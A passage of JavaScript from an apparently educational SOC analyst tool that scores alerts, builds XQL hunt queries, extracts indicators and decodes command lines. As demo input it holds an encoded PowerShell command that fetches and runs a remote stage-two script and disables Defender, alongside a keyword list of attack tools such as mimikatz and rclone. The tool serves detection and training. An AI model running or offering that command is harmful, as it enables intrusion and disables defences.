  if(s>=70){v="True positive likely: contain and escalate";col="var(--crit)";path=[["Isolate the endpoint",L.ac[1],"Contain first. Isolation keeps telemetry flowing for the investigation."],["Escalate to Tier 2 / IR","Incident › Assign + set severity","Attach the causality chain and indicators."],["Scope the fleet",L.xql[1],"Run this alert's hunts with host and user filled in."],["Block indicators",L.tim[1],"Mark the hash, domain and IP as malicious."],["Write the report","IntelHunt › Report Builder","Generate the incident report and log the verdict."]]}
  else if(s>=40){v="Inconclusive: investigate further";col="var(--high)";path=[["Walk the process tree",L.cgo[1],"Confirm parent, signer and what the process touched."],["Compare with the user baseline",L.ident[1],"Normal hosts, hours and applications for the user."],["Enrich the indicators",L.tim[1],"Reputation, first-seen date and related activity."],["Decode the command","IntelHunt › Command Analyzer","Reveal hidden intent in the command line."],["Re-score","Verdict Copilot","Update the evidence and score again."]]}
  else{v="Likely benign: close with a reason";col="var(--low)";path=[["Document the reason","Incident › Resolve › False Positive / Known Activity","Write which evidence showed it was benign."],["Reduce the noise","Detection rules › Exceptions","Scope an exception to the exact process and host group, never globally."],["Document it","Report Builder","Add the verdict so the decision and its evidence are on record."]]}
  $("#cpNeedle").style.left=s+"%";
  $("#cpScore").textContent=`Score ${s}/100 · base ${BASE[cop.s]} from ${cop.s}`;
  $("#cpVerdict").textContent=v;$("#cpVerdict").style.color=col;
  $("#cpWhy").textContent=why.length?"Evidence considered: "+why.join("; ")+".":"No evidence selected. The score reflects severity only.";
  $("#cpWf").innerHTML=DG.waterfall([{t:`Severity base (${cop.s})`,v:BASE[cop.s]||30},...QS.filter((q,i)=>$("#cpq"+i).checked).map(q=>({t:q[0],v:q[1]}))]);
  $("#cpPath").innerHTML=path.map(p=>`<li><div><div class="where">${esc(p[0])}</div><div class="path">${esc(p[1])}</div><div class="why">${esc(p[2])}</div></div></li>`).join("");
  return {score:s,v};
}

/* ================= Ask -> XQL ================= */
const PROCS=["powershell","pwsh","cmd","rundll32","regsvr32","certutil","bitsadmin","mshta","wscript","cscript","wmic","psexec","rclone","schtasks","vssadmin","nltest","whoami","curl","7z","winword","excel","outlook","chrome","msedge","w3wp","mimikatz","procdump","mstsc","explorer","svchost","msbuild","python","bash"];
const EX=["which hosts ran powershell with network connections to port 443 in the last 3 days","count failed logons for user admin.svc in the last 24 hours","files ending in .dmp created on host SRV-APP01 today","dns lookups to cdn-sync-update.net in the last 7 days","top processes connecting to 203.0.113.50 this week","registry run key changes by rundll32 in the last 2 days","which hosts ran rclone this month"];
function parseAsk(t){
  const s=t.toLowerCase(),p={};let m;
  if(m=s.match(/last\s+(\d+)\s*(minute|min|hour|hr|day|week|month)s?/)){const u={minute:"m",min:"m",hour:"h",hr:"h",day:"d",week:"w",month:"mo"}[m[2]];p.tf=u==="w"?(m[1]*7)+"d":u==="mo"?(m[1]*30)+"d":m[1]+u}
  else if(/today|24 ?h/.test(s))p.tf="24h";else if(/yesterday/.test(s))p.tf="2d";else if(/this week|past week|last week/.test(s))p.tf="7d";else if(/month/.test(s))p.tf="30d";else p.tf="7d";
  if(m=t.match(/\bhost(?:name)?\s+([A-Za-z0-9._-]+)/i))p.host=m[1];
  if(m=t.match(/\b(?:user|account)\s+([A-Za-z0-9._\\@-]+)/i))p.user=m[1];
  if(m=t.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/))p.ip=m[0];
  if(m=s.match(/\bport\s+(\d{1,5})/))p.port=m[1];
  if(m=t.match(/\b[a-f0-9]{64}\b/i))p.hash=m[0];
  if(m=s.match(/ending in\s+\.?([a-z0-9]+)/)||s.match(/\.(dmp|exe|dll|ps1|zip|7z|rar|vbs|js|hta|lnk|iso)\b/))p.ext=m[1];
  const dm=t.match(/\b(?:[a-z0-9-]+\.)+[a-z]{2,}\b/gi)||[];
  p.domain=dm.find(d=>!/^\d/.test(d)&&!/\.(exe|dll|dmp|ps1|zip|7z|rar|vbs|js|hta|lnk|iso|svc)$/i.test(d)&&!(p.host&&d.toLowerCase()===p.host.toLowerCase())&&!(p.user&&d.toLowerCase()===p.user.toLowerCase()));
  p.procs=PROCS.filter(x=>new RegExp("\\b"+x+"\\b").test(s));
  if(/registry|run key|autorun/.test(s))p.type="REGISTRY";
  else if(/\bdns\b|lookup|resolve/.test(s))p.type="DNS";
  else if(/logon|login|sign.?in|authentic/.test(s))p.type="AUTH";
  else if(/connect|network|traffic|port|beacon|talk/.test(s)||p.ip||p.port)p.type="NETWORK";
  else if(/file|wrote|written|created|dropped|ending in/.test(s)||p.ext)p.type="FILE";
  else p.type="PROCESS";
  p.fail=/fail/.test(s);p.success=/success/.test(s);
  p.agg=/which hosts|what hosts/.test(s)?"hosts":/how many|count|top|most|number of/.test(s)?"count":null;
  return p;
}
function buildAsk(t){
  const p=parseAsk(t),lines=[],exp=[];
  const add=(l,e)=>{lines.push(l);exp.push([l.replace(/^\| /,""),e])};
  add(`config timeframe = ${p.tf}`,`Search window of ${p.tf}. Setting it first keeps the query fast.`);
  if(p.type==="AUTH"){
    add("| datamodel","Searches the XDM data model, so every authentication source is read in one schema.");
    add(`| filter xdm.event.type ~= "(?i)(auth|logon|login)"`,"Keeps authentication events.");
    if(p.fail)add("| filter xdm.event.outcome = XDM_CONST.OUTCOME_FAILED","Failed attempts only.");
    if(p.success)add("| filter xdm.event.outcome = XDM_CONST.OUTCOME_SUCCESS","Successful attempts only.");
    if(p.user)add(`| filter xdm.source.user.username = "${p.user}"`,"Limits to this account.");
    if(p.ip)add(`| filter xdm.source.ipv4 = "${p.ip}"`,"Limits to this source IP.");
    if(p.agg)add("| comp count() as attempts by xdm.source.user.username, xdm.source.ipv4, xdm.event.outcome\n| sort desc attempts","Counts attempts per user, source and outcome.");
    else add("| fields _time, xdm.source.user.username, xdm.source.ipv4, xdm.source.location.country, xdm.event.outcome","Shows the key columns for each login.");
  }else{
    add("| dataset = xdr_data","Endpoint telemetry collected by the XSIAM agent.");
    const ev={PROCESS:"ENUM.PROCESS",NETWORK:"ENUM.NETWORK",FILE:"ENUM.FILE",REGISTRY:"ENUM.REGISTRY"}[p.type];
    if(ev)add(`| filter event_type = ${ev}`,`Keeps ${p.type.toLowerCase()} events.`);
    if(p.type==="DNS")add("| filter dns_query_name != null","Keeps DNS lookups.");
    if(p.host)add(`| filter agent_hostname = "${p.host}"`,"Limits to this host.");
    if(p.user)add(`| filter actor_effective_username contains "${p.user}"`,"Limits to this user.");
    if(p.procs.length){const fld=p.type==="PROCESS"?"action_process_image_name":"actor_process_image_name";add(`| filter ${fld} ~= "(?i)(${p.procs.join("|")})"`,p.type==="PROCESS"?"Matches the process that was started.":"Matches the process that performed the action.")}
    if(p.ip)add(`| filter action_remote_ip = "${p.ip}"`,"Limits to this remote IP.");
    if(p.port)add(`| filter action_remote_port = ${p.port}`,"Limits to this destination port.");
    if(p.domain)add(p.type==="DNS"?`| filter dns_query_name = "${p.domain}"`:`| filter action_external_hostname = "${p.domain}" or dns_query_name = "${p.domain}"`,"Limits to this domain.");
    if(p.hash)add(`| filter action_file_sha256 = "${p.hash}" or action_process_image_sha256 = "${p.hash}"`,"Matches the file or process hash.");
    if(p.ext)add(`| filter action_file_name ~= "(?i)\\.${p.ext}$"`,`Files with the .${p.ext} extension.`);
    const F={PROCESS:"_time, agent_hostname, actor_effective_username, actor_process_image_name, action_process_image_name, action_process_image_command_line",NETWORK:"_time, agent_hostname, actor_process_image_name, action_remote_ip, action_remote_port, action_external_hostname",FILE:"_time, agent_hostname, actor_process_image_name, action_file_path, action_file_sha256",REGISTRY:"_time, agent_hostname, actor_process_image_name, action_registry_key_name, action_registry_value_name, action_registry_data",DNS:"_time, agent_hostname, actor_process_image_name, dns_query_name"}[p.type];
    const G={PROCESS:"action_process_image_name",NETWORK:"actor_process_image_name, action_remote_ip",FILE:"actor_process_image_name",REGISTRY:"actor_process_image_name",DNS:"dns_query_name"}[p.type];
    if(p.agg==="hosts")add(`| comp count() as events by agent_hostname, ${G}\n| sort desc events`,"Groups results per host so you see which machines are involved.");
    else if(p.agg)add(`| comp count() as events by ${G}\n| sort desc events`,"Counts and ranks the results.");
    else add(`| fields ${F}`,"Shows the columns that matter for this event type.");
  }
  xqlBlocks($("#aOut"),[["Query",lines.join("\n")]]);
  $("#aExp").innerHTML=exp.map(e=>`<li><code>${esc(e[0])}</code><span class="muted">${esc(e[1])}</span></li>`).join("");
}
$("#aEx").insertAdjacentHTML("beforeend",EX.map(e=>`<button class="chip">${esc(e)}</button>`).join(""));
$$("#aEx .chip").forEach(c=>c.onclick=()=>{$("#aq").value=c.textContent;buildAsk(c.textContent)});
$("#aGo").onclick=()=>{const v=$("#aq").value.trim();if(v)buildAsk(v)};
$("#aq").addEventListener("keydown",e=>{if(e.key==="Enter"){const v=e.target.value.trim();if(v)buildAsk(v)}});

/* ================= IOC extraction (shared) ================= */
function refang(t){return t.replace(/\[\.\]|\(\.\)|\{\.\}|\[dot\]/gi,".").replace(/hxxp/gi,"http").replace(/\[:\]/g,":").replace(/\[@\]/g,"@")}
function defang(t){return t.replace(/\./g,"[.]").replace(/^http/i,"hxxp")}
function extract(txt){
  const t=refang(txt);const u=a=>[...new Set(a)];
  const urls=u(t.match(/https?:\/\/[^\s"'<>)]+/gi)||[]);
  return {
    ips:u(t.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g)||[]),
    doms:u((t.match(/\b(?:[a-z0-9-]+\.)+(?:com|net|org|io|ru|cn|xyz|top|info|biz|co|me|online|site|cc|tk|sa|app|dev|live|shop|club|pw|su|ws)\b/gi)||[]).map(d=>d.toLowerCase())),
    urls, sha256:u(t.match(/\b[a-f0-9]{64}\b/gi)||[]), sha1:u(t.match(/\b[a-f0-9]{40}\b/gi)||[]), md5:u(t.match(/\b[a-f0-9]{32}\b/gi)||[]),
    emails:u(t.match(/\b[\w.+-]+@[\w-]+(?:\.[\w-]+)+\b/g)||[])
  };
}
const IOC_ROWS=r=>[["IPv4",r.ips],["Domains",r.doms],["URLs",r.urls],["Emails",r.emails],["SHA256",r.sha256],["SHA1",r.sha1],["MD5",r.md5]];
function iocHtml(r){const rows=IOC_ROWS(r).filter(x=>x[1].length);return rows.length?rows.map(([k,v])=>`<div class="ioc-row"><b>${k}</b>${v.map(i=>`<span class="tag">${esc(i)}</span>`).join("")}</div>`).join(""):'<p class="muted" style="margin:0">No indicators found in the text.</p>'}
function iocQueries(r){
  const list=a=>a.map(x=>`"${x}"`).join(", ");const Q=[];
  if(r.ips.length){Q.push(["Endpoints that contacted the IPs",X("30d")+`| filter event_type = ENUM.NETWORK and action_remote_ip in (${list(r.ips)})\n| comp count() as conns, min(_time) as first_seen by agent_hostname, actor_process_image_name, action_remote_ip\n| sort desc conns`]);
    Q.push(["All log sources with the IPs (XDM)",DM("30d")+`| filter xdm.target.ipv4 in (${list(r.ips)}) or xdm.source.ipv4 in (${list(r.ips)})\n| comp count() as events, sum(xdm.source.sent_bytes) as bytes_out by xdm.source.ipv4, xdm.target.ipv4`])}
  if(r.doms.length)Q.push(["DNS lookups and connections to the domains",X("30d")+`| filter dns_query_name in (${list(r.doms)}) or action_external_hostname in (${list(r.doms)})\n| comp count() as hits, min(_time) as first_seen by agent_hostname, actor_process_image_name`]);
  if(r.sha256.length)Q.push(["Files and processes with the SHA256",X("30d")+`| filter action_file_sha256 in (${list(r.sha256)}) or action_process_image_sha256 in (${list(r.sha256)})\n| fields _time, agent_hostname, action_file_path, action_process_image_path, actor_effective_username`]);
  if(r.md5.length)Q.push(["Files with the MD5",X("30d")+`| filter action_file_md5 in (${list(r.md5)}) or action_process_image_md5 in (${list(r.md5)})\n| fields _time, agent_hostname, action_file_path`]);
  return Q;
}
const SAMPLE=`Example input
Phishing URL: hxxps://invoice-portal-secure[.]com/login
Sender: billing@invoice-portal-secure[.]com
Second stage hosted on 203.0.113[.]47 and 198.51.100.13 over port 443
Beacon domain: cdn-sync-update[.]net
Dropper SHA256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
Loader MD5: 44d88612fea8a8f36de82e1278abb02f`;
let lastIoc=null;
function runHunt(){
  lastIoc=extract($("#hIn").value);
  const total=IOC_ROWS(lastIoc).reduce((n,x)=>n+x[1].length,0);
  $("#hCount").textContent=total+" indicators";
  $("#hOut").innerHTML=iocHtml(lastIoc);
  const Q=iocQueries(lastIoc);
  if(Q.length)xqlBlocks($("#hXql"),Q);else $("#hXql").innerHTML='<p class="muted" style="margin:0">Hunt queries are generated from the indicators above.</p>';
}
const iocFlat=(f)=>IOC_ROWS(lastIoc).flatMap(([k,v])=>v.map(f)).join("\n");
$("#hDefang").onclick=()=>copyText(iocFlat(defang));
$("#hRefang").onclick=()=>copyText(iocFlat(x=>x));
$("#hSample").onclick=()=>{$("#hIn").value=SAMPLE;runHunt()};
$("#hGo").onclick=runHunt;

/* ================= Command Analyzer ================= */
function utf16b64(s){let b="";for(const ch of s){const c=ch.charCodeAt(0);b+=String.fromCharCode(c&255,c>>8)}return btoa(b)}
function decodeB64(s){
  try{const bin=atob(s.replace(/\s/g,""));let zeros=0;for(let i=1;i<bin.length;i+=2)if(bin.charCodeAt(i)===0)zeros++;
    if(zeros>bin.length/4){let o="";for(let i=0;i<bin.length-1;i+=2)o+=String.fromCharCode(bin.charCodeAt(i)|(bin.charCodeAt(i+1)<<8));return o}
    const o=decodeURIComponent(escape(bin));return /^[\x09\x0a\x0d\x20-\x7e]+$/.test(o)?o:null}catch(e){return null}
}
const CMD_SAMPLE=`powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc ${utf16b64("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/stage2.ps1'); Set-MpPreference -DisableRealtimeMonitoring $true")}`;
const TECH_TAC=Object.assign(Object.fromEntries(A.map(a=>[a.t,a.ta])),{"T1564.003":"TA0005","T1140":"TA0005","T1197":"TA0005","T1218.005":"TA0005","T1218.010":"TA0005","T1218.011":"TA0005","T1087":"TA0007","T1021":"TA0008","T1027":"TA0005","T1059.001":"TA0002","T1105":"TA0011"});
const tacOf=t=>TECH_TAC[t]||TECH_TAC[t.split(".")[0]]||"TA0002";
function analyzeCmd(){
  const raw=$("#cmdIn").value.trim();if(!raw)return;
  const decoded=[];
  const m1=raw.match(/-e(?:nc|ncodedcommand|c)?\s+([A-Za-z0-9+/=]{16,})/i);if(m1){const d=decodeB64(m1[1]);if(d)decoded.push(["-EncodedCommand (UTF-16LE base64)",d])}
  (raw.match(/frombase64string\(\s*['"]([A-Za-z0-9+/=]{16,})['"]/gi)||[]).forEach(x=>{const b=x.match(/['"]([A-Za-z0-9+/=]+)['"]/)[1];const d=decodeB64(b);if(d)decoded.push(["FromBase64String()",d])});
  const all=raw+"\n"+decoded.map(d=>d[1]).join("\n");
  const hits=CMD_RULES.filter(r=>r[0].test(all));
  const s=Math.min(100,hits.reduce((n,r)=>n+r[3],0));
  $("#cmdNeedle").style.left=s+"%";
  $("#cmdScore").textContent=`Score ${s}/100 · ${hits.length} findings`;
  const v=s>=60?["Malicious behavior very likely","var(--crit)"]:s>=30?["Suspicious: investigate","var(--high)"]:s>0?["Low risk on its own","var(--med)"]:["No known suspicious patterns","var(--low)"];
  $("#cmdVerdict").textContent=v[0];$("#cmdVerdict").style.color=v[1];
  const groups=TACTICS.map(t=>[t,hits.filter(r=>tacOf(r[2])===t[0])]).filter(g=>g[1].length);
  $("#cmdChain").innerHTML=groups.length?DG.flow(groups.map(([t,rs],j)=>({k:t[1],t:rs.map(r=>r[1]).join(" · "),s:[...new Set(rs.map(r=>r[2]))].join(", "),tone:j===groups.length-1?"crit":"steel"})),{compact:true}):'<p class="muted" style="margin:0">No attack stages detected in this command.</p>';
  $("#cmdFlags").innerHTML=hits.length?hits.sort((a,b)=>b[3]-a[3]).map(r=>{const al=A.find(a=>a.t===r[2]||a.t.startsWith(r[2]+"."));return `<li><span class="wt">+${r[3]}</span><span><b>${esc(r[1])}</b><span class="hb-t" style="display:block;margin:6px 0 4px;max-width:220px"><i style="width:${r[3]/35*100}%;background:var(--crit)"></i></span><span class="muted small">${esc(r[4])}</span>${al?`<br><button class="linkbtn small" data-n="${esc(al.n)}">Hunt guide: ${esc(al.n)} →</button>`:""}</span><a class="mono small" href="https://attack.mitre.org/techniques/${r[2].replace(".","/")}/" target="_blank" rel="noopener">${r[2]}</a></li>`}).join(""):'<li><span></span><span class="muted">Nothing matched the rule set. Still check the parent process and signer in Causality View.</span><span></span></li>';
  $$("#cmdFlags .linkbtn").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)));
  $("#cmdDec").innerHTML=decoded.length?decoded.map(d=>`<div class="xql"><div class="xqlh"><span>${esc(d[0])}</span></div><pre class="code decoded">${esc(d[1])}</pre></div>`).join(""):'<p class="muted" style="margin:0">No encoded content found. The command is shown as written.</p>';
  $("#cmdIoc").innerHTML=iocHtml(extract(all));
  const exe=(raw.match(/^\s*"?([^\s"]+?\.exe|[a-z0-9_-]+)(?=["\s])/i)||[])[1]||"";
  const tok=(raw.match(/(-enc\w*|downloadstring|frombase64string|urlcache|\/transfer|minidump|vssadmin|schtasks|reg\s+save|set-mppreference|\/node:)/i)||[])[1]||raw.split(/\s+/).slice(1,3).join(" ");
  const base=exe.split(/[\\/]/).pop();
  xqlBlocks($("#cmdXql"),[["Same pattern on all hosts",X("30d")+`| filter event_type = ENUM.PROCESS${base?`\n| filter action_process_image_name ~= "(?i)${base.replace(/[.*+?^${}()|[\]\\]/g,"\\\\$&")}"`:""}\n| filter action_process_image_command_line contains "${tok.replace(/"/g,'\\"')}"\n| comp count() as runs, min(_time) as first_seen by agent_hostname, actor_process_image_name, actor_effective_username\n| sort desc runs`],["What the same parent launched (process tree context)",X("24h")+`| filter agent_hostname = "{HOST}" and event_type = ENUM.PROCESS${base?`\n| filter actor_process_image_name ~= "(?i)${base.replace(/[.*+?^${}()|[\]\\]/g,"\\\\$&")}"`:""}\n| fields _time, action_process_image_name, action_process_image_command_line`]]);
}
$("#cmdSample").onclick=()=>{$("#cmdIn").value=CMD_SAMPLE;analyzeCmd()};
$("#cmdGo").onclick=analyzeCmd;

/* ================= Report Builder ================= */
const ACTS=["Endpoint isolated","Malicious process terminated","File quarantined","Hash added to block list","Domain / IP blocked","Account password reset","Sessions revoked","Account disabled","Persistence removed","Threat Intel updated with IOCs"];
$("#rActs").innerHTML=ACTS.map((a,i)=>`<label for="ra${i}"><input type="checkbox" id="ra${i}"${i<2?" checked":""}>${a}</label>`).join("");
$("#rIoc").value=SAMPLE.split("\n").slice(1).join("\n");
const TPLS=[["incident","Incident report","Full technical report for your lead and the IR team"],["exec","Executive brief","One page for managers: what, impact, status, decisions"],["intern","Intern case study","Your investigation, reasoning and learning, graded for interns"]];
let rTpl="incident",rFmt="text",RTL=[],rScen=null;
const IMPACT={"Initial Access":"An attacker gained a foothold in the environment.","Execution":"Attacker code ran on at least one endpoint.","Persistence":"The attacker set up a way to survive reboots and password changes.","Privilege Escalation":"The attacker obtained administrative or SYSTEM rights.","Defense Evasion":"Security controls were weakened or evidence was removed.","Credential Access":"Credentials stored on affected hosts must be treated as compromised.","Discovery":"The attacker mapped users, hosts or defenses.","Lateral Movement":"The attacker reached additional hosts.","Collection":"Business data was gathered for theft.","Command & Control":"A remote control channel to the attacker was active.","Exfiltration":"Data left the environment; a data-breach assessment is required.","Impact":"Availability or integrity of business data was affected."};
$("#rTpl").innerHTML=TPLS.map(t=>`<button class="seg" data-t="${t[0]}" title="${esc(t[2])}">${t[1]}</button>`).join("");
$("#rFmt").innerHTML=[["text","Text"],["md","Markdown"]].map(t=>`<button class="seg" data-f="${t[0]}">${t[1]}</button>`).join("");
$("#rScen").innerHTML=`<option value="">Load a Log Lab scenario…</option>`+LOG_SCEN.map(s=>`<option value="${s.id}">${s.os} · ${esc(s.title)}</option>`).join("");
function setTpl(t){rTpl=t;$$("#rTpl .seg").forEach(b=>b.classList.toggle("on",b.dataset.t===t));$("#rIntern").hidden=t!=="intern";$("#rTplD").textContent=TPLS.find(x=>x[0]===t)[2];buildReport()}
$$("#rTpl .seg").forEach(b=>b.onclick=()=>setTpl(b.dataset.t));
$$("#rFmt .seg").forEach(b=>b.onclick=()=>{rFmt=b.dataset.f;$$("#rFmt .seg").forEach(x=>x.classList.toggle("on",x===b));buildReport()});
$("#rLoad").onclick=()=>{const v=$("#rScen").value;if(v)loadReportScenario(v)};
function loadReportScenario(id,tpl){
  const sc=LOG_SCEN.find(s=>s.id===id);if(!sc)return;rScen=sc;
  COR=[...new Set(sc.lines.map(l=>byName(l.al)).filter(Boolean))];renderCor();
  RTL=sc.lines.filter(l=>l.m!=="info").map(l=>({t:l.t.slice(0,8),src:l.src+(l.eid?" "+l.eid:""),s:l.s,host:l.host,why:l.why,rep:l.rep}));
  const o=sc.lines.map(l=>Object.fromEntries(l.pairs));
  const users=[...new Set(o.flatMap(x=>[x.TargetUserName,x.user,x.sudo_user,x.SubjectUserName,x.User,x.SourceUser]).filter(u=>u&&!/^(-|admin|SRV-|NT AUTHORITY|.*\$$)/i.test(u)&&!/^(invalid|root)$/.test(u)).map(u=>u.split("@")[0].split("\\").pop()))].slice(0,6);
  const set=(id,v)=>{$("#"+id).value=v};
  set("rId",(typeof CASES!=="undefined"&&CASES[id]?CASES[id].code:"SIM-"+id.toUpperCase()));
  set("rSev",sc.sev);set("rHosts",[...new Set(sc.lines.map(l=>l.host))].join(", "));set("rUsers",users.join(", "));
  set("rWindow",`${sc.date} ${sc.lines[0].t.slice(0,5)}–${sc.lines[sc.lines.length-1].t.slice(0,5)} UTC`);
  set("rVerdict","True positive");set("rConf","High");set("rStatus",tpl==="intern"?"Open – investigating":"Contained");
  const r=extract(sc.lines.map(l=>l.raw).join("\n"));set("rIoc",IOC_ROWS(r).flatMap(x=>x[1]).filter(i=>!/^10\.|corp\.example|microsoft|office365/.test(i)).join("\n"));
  set("rNotes",tpl==="intern"?"":sc.story);
  ACTS.forEach((a,i)=>{$("#ra"+i).checked=tpl==="intern"?false:i<2||/Account password|Persistence|Hash/.test(a)});
  $("#rScen").value=id;$("#rSrcNote").textContent=`Loaded: ${sc.title} · ${COR.length} alerts · ${RTL.length} timeline events`;
  setTpl(tpl||rTpl);
}
window.loadReportScenario=loadReportScenario;
function rSections(){
  const {sorted,hit,risk,h,w}=corAnalysis();
  const val=id=>$("#"+id).value.trim();
  const acts=ACTS.filter((a,i)=>$("#ra"+i).checked);
  const r=extract(val("rIoc"));const iocs=IOC_ROWS(r).filter(x=>x[1].length);
  const cats=[...new Set(sorted.map(a=>a.c))];
  const uniq=a=>a.filter((x,i)=>a.indexOf(x)===i);
  const contain=uniq(cats.flatMap(c=>CATINFO[c].contain)),erad=uniq(cats.flatMap(c=>CATINFO[c].eradicate)),rec=uniq(cats.flatMap(c=>CATINFO[c].recover));
  const verdict=val("rVerdict"),conf=val("rConf"),notes=val("rNotes");
  const hdr={title:{incident:"Incident Report",exec:"Executive Brief",intern:"Intern Case Study"}[rTpl],kv:[["Incident ID",val("rId")||"[incident id]"],["Severity",val("rSev")],["Status",val("rStatus")],["Verdict",`${verdict} (${conf} confidence)`],["Analyst",val("rAnalyst")||"[analyst]"],["Time window",val("rWindow")||"[time window, UTC]"],["Report date",new Date().toLocaleString()],["Risk score",`${risk}/100 · ${hit.size} of 12 ATT&CK tactics observed`]]};
  const mitre={head:["Technique","Name","Tactic"],rows:sorted.map(a=>[a.t,a.tn,tacName(a.ta)])};
  const tl=RTL.length?{head:["Time (UTC)","Host","Source","Event"],rows:RTL.map(x=>[x.t,x.host,x.src,x.s+(x.rep?` (×${x.rep})`:"")])}:{head:["Stage","Alert"],rows:sorted.map(a=>[tacName(a.ta),a.n])};
  const iocL=iocs.flatMap(([k,v])=>v.map(i=>`${k}: ${defang(i)}`));
  if(rTpl==="exec")return {hdr,S:[
    ["What happened",[`${h}. ${w}`,`${sorted.length} related alerts on ${val("rHosts")||"[hosts]"}${val("rUsers")?`, involving ${val("rUsers")}`:""}.`]],
    ["Business impact",cats.map(c=>IMPACT[c]).slice(0,4)],
    ["Current status",[`${val("rStatus")}. Verdict: ${verdict} (${conf} confidence).`,acts.length?`Done so far: ${acts.join(", ").toLowerCase()}.`:"No containment actions yet."]],
    ["Decisions and support needed",{list:uniq([...contain,...erad]).filter(x=>!acts.some(a=>x.toLowerCase().includes(a.split(" ")[0].toLowerCase()))).slice(0,4)}],
    ["Risk if we wait",[risk>=70?"High: the attack has reached late stages; delay increases data loss or downtime.":risk>=40?"Medium: the attacker is active; containment now prevents spread.":"Low to medium: activity is early or limited, but should be closed out."]]
  ]};
  if(rTpl==="intern"){
    const steps=sorted.flatMap(a=>a.w.slice(0,2).map(x=>`${L[x[0]][0]} (${a.n}): ${x[1]}`));
    return {hdr,S:[
      ["Case summary",[notes||"[Write the case in your own words: who, what, where, when.]",`Working hypothesis: ${h}.`]],
      ["My investigation steps",{list:[...(rScen?[`Replayed the ${rScen.os} logs for ${rScen.title} in the Log Lab (${rScen.lines.length} distinct lines across ${[...new Set(rScen.lines.map(l=>l.src))].join(", ")}).`]:[]),...steps.slice(0,8),"Correlated the alerts in the Incident Correlator to build the attack story."],num:true}],
      ["Evidence I found",RTL.length?{table:tl}:{list:sorted.map(a=>`${a.n}: ${a.ins[0]}`)}],
      ["Techniques I identified",{table:mitre}],
      ["My verdict and reasoning",[`${verdict} with ${conf.toLowerCase()} confidence.`,RTL.length?`Key proof: ${RTL.filter((x,i)=>i<3).map(x=>x.s.toLowerCase()).join("; ")}.`:"[Explain which evidence decided your verdict.]"]],
      ["Indicators",{list:iocL.length?iocL:["None recorded"]}],
      ["What I learned",[val("rLearn")||"[What was new to you in this case?]"]],
      ["Questions for my mentor",[val("rAsk")||"[What are you still unsure about?]"]],
      ["Skills practiced",{list:uniq([...(rScen?[...new Set(rScen.lines.map(l=>`Reading ${l.src} logs`))]:[]),...cats.map(c=>`Recognizing ${c} activity`),"Mapping evidence to MITRE ATT&CK","Writing an investigation report"])}],
      ["Next time I will",{list:["Start from the Causality Group Owner, not the alerting process","Run every indicator across all hosts before deciding","Write notes while investigating, not after"]}]
    ]};
  }
  return {hdr,S:[
    ["Bottom line",[`Verdict: ${verdict} (${conf} confidence). ${h}.`,w,cats.length?`Impact: ${cats.map(c=>IMPACT[c]).slice(0,2).join(" ")}`:"",contain.length?`Needed now: ${contain.slice(0,2).join("; ").toLowerCase()}.`:""].filter(Boolean)],
    ...(notes?[["Analyst notes",[notes]]]:[]),
    ["Scope",{list:[`Hosts: ${val("rHosts")||"[hosts]"}`,`Accounts: ${val("rUsers")||"[accounts]"}`,`Time window: ${val("rWindow")||"[time window]"}`,`Alerts analyzed: ${sorted.length} across ${cats.length} attack stage(s)`,`Data sources: ${rScen?[...new Set(rScen.lines.map(l=>l.src))].join(", ")+", XSIAM incident":"XSIAM incident, xdr_data, XDM"}`]}],
    ["Timeline",{table:tl}],
    ["Attack narrative",{list:sorted.map(a=>`[${tacName(a.ta)}] ${a.n}: ${a.sum}`),num:true}],
    ["MITRE ATT&CK mapping",{table:mitre}],
    ["Evidence and where it was found",{list:sorted.map(a=>`${a.n}: ${a.ins[0]} (XSIAM: ${L[a.w[0][0]][1]})`)}],
    ["Indicators of compromise (defanged)",{list:iocL.length?iocL:["None recorded"]}],
    ["Impact assessment",{list:cats.map(c=>`${c}: ${IMPACT[c]}`)}],
    ["Actions taken",{list:acts.length?acts:["None yet"]}],
    ["Recommended next steps",{list:[...contain.filter(x=>!acts.some(a=>x.toLowerCase().includes(a.split(" ")[0].toLowerCase()))).map(x=>"Contain: "+x),...erad.map(x=>"Eradicate: "+x),...rec.map(x=>"Recover: "+x)].slice(0,10)}],
    ["Detection and lessons learned",{list:["Add confirmed indicators to Threat Intel Management",`Review detection coverage for ${sorted.map(a=>a.t).slice(0,5).join(", ")||"the observed techniques"} in the ATT&CK Map`,"Tune noisy rules seen during this investigation with scoped exceptions","Share this case with the team as a training example"]}],
    ["Appendix: hunt queries used",{code:sorted.slice(0,3).map(a=>`-- ${a.x[0][0]} (${a.n})\n${fill(a.x[0][1])}`)}]
  ]};
}
function renderReport({hdr,S},f){
  const out=[];const L60="─".repeat(60);
  const tbl=t=>{if(f==="md")return [`| ${t.head.join(" | ")} |`,`| ${t.head.map(()=>"---").join(" | ")} |`,...t.rows.map(r=>`| ${r.map(c=>String(c).replace(/\|/g,"\\|")).join(" | ")} |`)].join("\n");
    const wd=t.head.map((h,i)=>Math.min(34,Math.max(h.length,...t.rows.map(r=>String(r[i]).length))));const cut=(s,n)=>{s=String(s);return s.length>n?s.slice(0,n-1)+"…":s.padEnd(n)};
    return [t.head.map((h,i)=>cut(h,wd[i])).join("  "),wd.map(n=>"-".repeat(n)).join("  "),...t.rows.map(r=>r.map((c,i)=>i===r.length-1?String(c):cut(c,wd[i])).join("  "))].join("\n")};
  if(f==="md"){out.push(`# ${hdr.title}`,"",`| Field | Value |`,`| --- | --- |`,...hdr.kv.map(([k,v])=>`| ${k} | ${v} |`))}
  else{out.push(hdr.title.toUpperCase(),L60,...hdr.kv.map(([k,v])=>`${k.padEnd(13)} : ${v}`))}
  S.forEach(([t,b],i)=>{
    out.push("",f==="md"?`## ${i+1}. ${t}`:`${i+1}. ${t.toUpperCase()}\n${L60}`);
    if(Array.isArray(b))out.push(b.join(f==="md"?"\n\n":"\n"));
    else if(b.table)out.push(b.table.rows.length?tbl(b.table):"n/a");
    else if(b.list)out.push((b.list.length?b.list:["n/a"]).map((x,j)=>(b.num?`${j+1}. `:"- ")+x).join("\n"));
    else if(b.code)out.push(b.code.length?b.code.map(c=>f==="md"?"```\n"+c+"\n```":c).join("\n\n"):"n/a");
